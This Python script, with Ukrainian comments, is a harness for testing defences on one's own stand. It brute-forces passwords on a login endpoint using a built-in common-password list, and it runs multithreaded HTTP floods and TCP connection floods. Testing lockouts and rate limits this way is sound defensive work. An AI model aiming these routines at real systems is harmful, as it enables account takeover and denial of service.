"""Імітація атак для перевірки захисту (запускати лише проти власного стенду!).

  brute     — перебір паролів для одного логіна
  flood     — HTTP-флуд (багато потоків, keep-alive)
  connflood — флуд нових TCP-з'єднань (перевірка правил iptables)
"""
from __future__ import annotations

import argparse
import json
import socket
import threading
import time
from collections import Counter
from pathlib import Path
from urllib.parse import urlparse

import requests
import urllib3

DEFAULT_WORDLIST = [
    "123456", "password", "12345678", "qwerty", "123456789", "12345", "1234", "111111", "1234567", "dragon",
    "123123", "baseball", "abc123", "football", "monkey", "letmein", "696969", "shadow", "master", "666666",
    "qwertyuiop", "123321", "mustang", "1234567890", "michael", "654321", "superman", "1qaz2wsx", "7777777",
    "121212", "000000", "qazwsx", "123qwe", "killer", "trustno1", "jordan", "jennifer", "zxcvbnm", "asdfgh",
    "hunter", "buster", "soccer", "harley", "batman", "andrew", "tigger", "sunshine", "iloveyou", "2000",
]


def brute(a) -> dict:
    words = Path(a.wordlist).read_text().split() if a.wordlist else list(DEFAULT_WORDLIST)
    if a.append:
        words.append(a.append)  # "вгаданий" пароль у кінці списку — щоб виміряти час до успіху без захисту
    s = requests.Session()
    stats, found, t0 = Counter(), None, time.perf_counter()
    for i, pw in enumerate(words[: a.max], 1):
        r = s.post(a.server + "/auth/login", json={"username": a.user, "password": pw}, timeout=15, verify=a.ca)
        stats[r.status_code] += 1
        if not a.quiet:
            print(f"{i:3d} {pw!r:16} -> {r.status_code} {r.json().get('detail', 'OK') if r.content else ''}")
        if r.status_code == 200:
            found = pw
            break
        if r.status_code in (429, 423) and a.stop_on_block:
            break
        if a.delay:
            time.sleep(a.delay)
    res = {"user": a.user, "attempts": sum(stats.values()), "status": dict(stats), "found": found,
           "elapsed_s": round(time.perf_counter() - t0, 2)}
    print(json.dumps(res, ensure_ascii=False))
    return res


def flood(a) -> dict:
    stop = time.perf_counter() + a.duration
    stats, lock = Counter(), threading.Lock()

    def worker():
        s = requests.Session()
        local = Counter()
        while time.perf_counter() < stop:
            try:
                r = s.get(a.server + a.path, timeout=5, verify=a.ca)
                local[r.status_code] += 1
            except requests.RequestException as e:
                local[type(e).__name__] += 1
        with lock:
            stats.update(local)

    ths = [threading.Thread(target=worker) for _ in range(a.threads)]
    t0 = time.perf_counter()
    for t in ths:
        t.start()
    for t in ths:
        t.join()
    dt = time.perf_counter() - t0
    total = sum(stats.values())
    res = {"threads": a.threads, "duration_s": round(dt, 2), "requests": total, "rps": round(total / dt, 1),
           "status": {str(k): v for k, v in stats.items()}}
    print(json.dumps(res))
    return res


def connflood(a) -> dict:
    u = urlparse(a.server)
    host, port = u.hostname, u.port or 443
    stop = time.perf_counter() + a.duration
    stats, lock = Counter(), threading.Lock()

    def worker():
        local = Counter()
        while time.perf_counter() < stop:
            try:
                with socket.create_connection((host, port), timeout=1):
                    local["connected"] += 1
            except socket.timeout:
                local["timeout(dropped)"] += 1
            except ConnectionRefusedError:
                local["refused"] += 1
            except OSError as e:
                local[type(e).__name__] += 1
        with lock:
            stats.update(local)

    ths = [threading.Thread(target=worker) for _ in range(a.threads)]
    for t in ths:
        t.start()
    for t in ths:
        t.join()
    res = {"threads": a.threads, "duration_s": a.duration, "result": dict(stats)}
    print(json.dumps(res))
    return res


def main() -> None:
    urllib3.disable_warnings()
    ap = argparse.ArgumentParser()
    ap.add_argument("--server", default="https://127.0.0.1:8443")
    ap.add_argument("--ca", default="server/certs/ca.crt")
    sub = ap.add_subparsers(dest="cmd", required=True)
    b = sub.add_parser("brute")
    b.add_argument("--user", required=True)
    b.add_argument("--wordlist")
    b.add_argument("--append", help="додати пароль у кінець списку")
    b.add_argument("--max", type=int, default=1000)
    b.add_argument("--delay", type=float, default=0)
    b.add_argument("--stop-on-block", action="store_true")
    b.add_argument("--quiet", action="store_true")
    f = sub.add_parser("flood")
    f.add_argument("--threads", type=int, default=32)
    f.add_argument("--duration", type=float, default=10)
    f.add_argument("--path", default="/health")
    c = sub.add_parser("connflood")
    c.add_argument("--threads", type=int, default=32)
    c.add_argument("--duration", type=float, default=10)
    a = ap.parse_args()
    {"brute": brute, "flood": flood, "connflood": connflood}[a.cmd](a)


if __name__ == "__main__":
    main()
